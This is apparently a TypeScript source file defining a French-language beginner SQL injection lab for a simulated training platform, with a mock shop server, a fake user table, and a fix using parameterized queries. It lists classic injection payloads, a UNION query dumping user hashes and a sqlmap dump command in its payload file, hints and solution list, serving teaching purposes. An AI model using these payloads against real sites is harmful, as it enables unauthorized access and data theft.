import type { Block, Database, Effect, HttpRequest, HttpResponse, LabDefinition, Page, TargetState } from "../engine/types";

const HOST = "shop.hackinx.lab";

const database: Database = {
  name: "shopdb",
  dbms: "MySQL 8.0",
  tables: [
    {
      name: "users",
      columns: ["id", "username", "email", "password_hash", "role"],
      rows: [
        ["1", "admin", "admin@shop.lab", "21232f297a57a5a743894a0e4a801fc3", "admin"],
        ["2", "marie", "marie@shop.lab", "5f4dcc3b5aa765d61d8327deb882cf99", "client"],
        ["3", "paul", "paul@shop.lab", "e10adc3949ba59abbe56e057f20f883e", "client"],
      ],
    },
    {
      name: "orders",
      columns: ["id", "user_id", "total", "status"],
      rows: [
        ["1001", "2", "129.00", "payée"],
        ["1002", "3", "49.00", "expédiée"],
      ],
    },
  ],
};

const BYPASS = /('|%27)\s*(or|\|\|)\s*('?\s*1\s*'?\s*=\s*'?\s*1|'[^']*'\s*=\s*'[^']*')|('|%27)\s*(or|\|\|).*(--|#)|admin'\s*--/i;
const UNION = /union\s+select/i;

function loginPage(msg?: { tone: "danger" | "success"; text: string }): Page {
  const blocks: Block[] = [
    { type: "hero", title: "Boutique Céleste", subtitle: "Espace d'administration" },
    ...(msg ? [{ type: "alert", tone: msg.tone, title: msg.tone === "success" ? "Connecté" : "Échec", text: msg.text } as Block] : []),
    {
      type: "form",
      action: "/login",
      method: "POST",
      fields: [
        { name: "username", label: "Identifiant", placeholder: "admin" },
        { name: "password", label: "Mot de passe", type: "password" },
      ],
      submit: "Se connecter",
      note: "Requête : SELECT * FROM users WHERE username='…' AND password='…'",
    },
  ];
  return { title: "Connexion admin", theme: "shop", brand: "Boutique Céleste", blocks };
}

function adminPage(): Page {
  return {
    title: "Panneau d'administration",
    theme: "admin",
    brand: "Boutique Céleste — Admin",
    user: "admin",
    blocks: [
      { type: "alert", tone: "danger", title: "Authentification contournée", text: "Vous êtes connecté en administrateur sans mot de passe valide." },
      { type: "heading", text: "Utilisateurs" },
      { type: "table", leak: true, caption: "SELECT * FROM users", columns: database.tables[0].columns, rows: database.tables[0].rows },
    ],
  };
}

function productPage(id: string, leaked?: string[][]): Page {
  const blocks: Block[] = [
    { type: "hero", title: "Fiche produit", subtitle: `id = ${id}` },
    { type: "cards", items: [{ title: "Casque audio", text: "129,00 €" }] },
  ];
  if (leaked) {
    blocks.push({ type: "heading", text: "Résultat de la requête UNION" });
    blocks.push({ type: "table", leak: true, caption: "UNION SELECT username, password_hash, role FROM users", columns: ["username", "password_hash", "role"], rows: leaked });
  }
  return { title: `Produit ${id}`, theme: "shop", brand: "Boutique Céleste", blocks };
}

function server(req: HttpRequest, state: TargetState): HttpResponse {
  const safe = state.defenses.includes("parametrized");

  if (req.path === "/login") {
    if (req.method !== "POST") return { status: 200, page: loginPage(), showInBrowser: true };
    const user = req.body.username ?? "";
    const pass = req.body.password ?? "";
    const injecting = BYPASS.test(user) || BYPASS.test(pass);
    if (injecting && !safe) {
      return {
        status: 200,
        page: adminPage(),
        showInBrowser: true,
        effects: [
          { type: "flag", id: "sqli:bypass" },
          { type: "loot", item: { id: "admin-login", title: "Contournement d'authentification", kind: "secret", text: `Entrée : ${user || pass}\n→ Connecté en tant qu'administrateur` } },
        ],
      };
    }
    if (injecting && safe) {
      return { status: 401, page: loginPage({ tone: "danger", text: "Injection neutralisée (requête paramétrée)." }), showInBrowser: true, effects: [{ type: "flag", id: "defended" }] };
    }
    const ok = user === "admin" && pass === "admin123";
    return { status: ok ? 200 : 401, page: ok ? adminPage() : loginPage({ tone: "danger", text: "Identifiants invalides." }), showInBrowser: true };
  }

  if (req.path === "/produit") {
    const id = req.query.id ?? "1";
    if (UNION.test(id) && !safe) {
      const leaked = database.tables[0].rows.map((r) => [r[1], r[3], r[4]]);
      return {
        status: 200,
        page: productPage(id, leaked),
        showInBrowser: true,
        effects: [
          { type: "flag", id: "sqli:union" },
          { type: "loot", item: { id: "union-users", title: "Fuite via UNION (users)", kind: "table", columns: ["username", "password_hash", "role"], rows: leaked } },
        ],
      };
    }
    if (UNION.test(id) && safe) {
      return { status: 400, page: productPage(id), showInBrowser: true, effects: [{ type: "flag", id: "defended" }] };
    }
    return { status: 200, page: productPage(id), showInBrowser: true };
  }

  return { status: 200, page: loginPage(), showInBrowser: true };
}

export const sqlInjectionLab: LabDefinition = {
  slug: "sql-injection",
  title: "Injection SQL",
  category: "Web",
  difficulty: "Débutant",
  duration: 20,
  summary: "Contournez une authentification avec ' OR '1'='1, extrayez des données par UNION, dumpez la base avec sqlmap — puis corrigez avec des requêtes paramétrées.",
  tags: ["injection", "OWASP A03", "SQL", "requêtes paramétrées"],
  owasp: "A03:2021",
  cwe: "CWE-89",
  briefing: {
    context: "La boutique Céleste construit ses requêtes SQL par concaténation de chaînes, sans séparer le code des données.",
    mission: "Contourner le login par injection, extraire la table users via UNION sur /produit, puis automatiser l'extraction avec sqlmap. Enfin, activer les requêtes paramétrées.",
    target: `http://${HOST}/`,
    tools: ["curl", "sqlmap", "open", "defense"],
  },
  startUrl: `http://${HOST}/login`,
  webHosts: [HOST],
  panels: ["browser", "serverlog"],
  commands: ["curl", "sqlmap", "open"],
  serverLogTitle: "access.log",
  server,
  database,
  sqli: [{ path: "/produit", param: "id", method: "GET", technique: "UNION query (3 colonnes)", payload: "1 UNION SELECT username,password_hash,role FROM users" }],
  files: {
    "payloads.txt": [
      "Contournement d'authentification :",
      "  username = admin' --",
      "  username = ' OR '1'='1",
      "",
      "Extraction par UNION (paramètre id de /produit) :",
      "  id = 1 UNION SELECT username,password_hash,role FROM users",
      "",
      "Automatisé :",
      '  sqlmap -u "http://shop.hackinx.lab/produit?id=1" --dump',
    ].join("\n"),
  },
  steps: [
    { flag: "sqli:bypass", title: "Contourner l'authentification", detail: "Se connecter sans mot de passe valide.", hint: `curl -d "username=admin' --&password=x" http://${HOST}/login` },
    { flag: "sqli:union", title: "Extraire des données par UNION", detail: "Injecter UNION SELECT dans /produit.", hint: `open "http://${HOST}/produit?id=1 UNION SELECT username,password_hash,role FROM users"` },
    { flag: "sqli:dump", title: "Automatiser avec sqlmap", detail: "Dumper la base simulée.", hint: `sqlmap -u "http://${HOST}/produit?id=1" --dump` },
    { flag: "defended", title: "Corriger avec des requêtes paramétrées", detail: "Les injections échouent alors.", hint: "defense on parametrized, puis rejouez une injection.", defense: true },
  ],
  defenses: [
    {
      id: "parametrized",
      title: "Requêtes paramétrées (préparées)",
      description: "Séparer le code SQL des données : l'entrée utilisateur devient un simple paramètre, jamais interprétée comme du SQL.",
      snippet: {
        lang: "js",
        code: `// Vulnérable : concaténation
db.query("SELECT * FROM users WHERE name='" + name + "'");

// Corrigé : requête paramétrée
db.query("SELECT * FROM users WHERE name = ?", [name]);`,
      },
    },
  ],
  explanation: {
    how: [
      "L'application insère l'entrée utilisateur directement dans la requête SQL.",
      "Une apostrophe bien placée referme la chaîne et injecte de la logique (' OR '1'='1, -- , UNION SELECT).",
      "On contourne l'authentification ou on exfiltre des tables entières.",
    ],
    impact: ["Contournement d'authentification, vol de données, modification/suppression, parfois exécution de commandes."],
    remediation: [
      "Requêtes paramétrées / ORM : jamais de concaténation.",
      "Principe du moindre privilège pour le compte SQL applicatif.",
      "Validation des entrées et messages d'erreur génériques.",
    ],
    references: [
      { label: "OWASP — SQL Injection", url: "https://owasp.org/www-community/attacks/SQL_Injection" },
      { label: "CWE-89 — SQL Injection", url: "https://cwe.mitre.org/data/definitions/89.html" },
    ],
  },
  motd: [`HACKINX — lab « Injection SQL ». Boutique sur ${HOST}.`, "Astuce : « cat payloads.txt » liste les charges utiles."],
  quiz: "web",
  solution: [
    `curl -d "username=admin' --&password=x" http://${HOST}/login`,
    `open "http://${HOST}/produit?id=1 UNION SELECT username,password_hash,role FROM users"`,
    `sqlmap -u "http://${HOST}/produit?id=1" --dump`,
    "defense on parametrized",
    `curl -d "username=admin' --&password=x" http://${HOST}/login`,
  ],
};
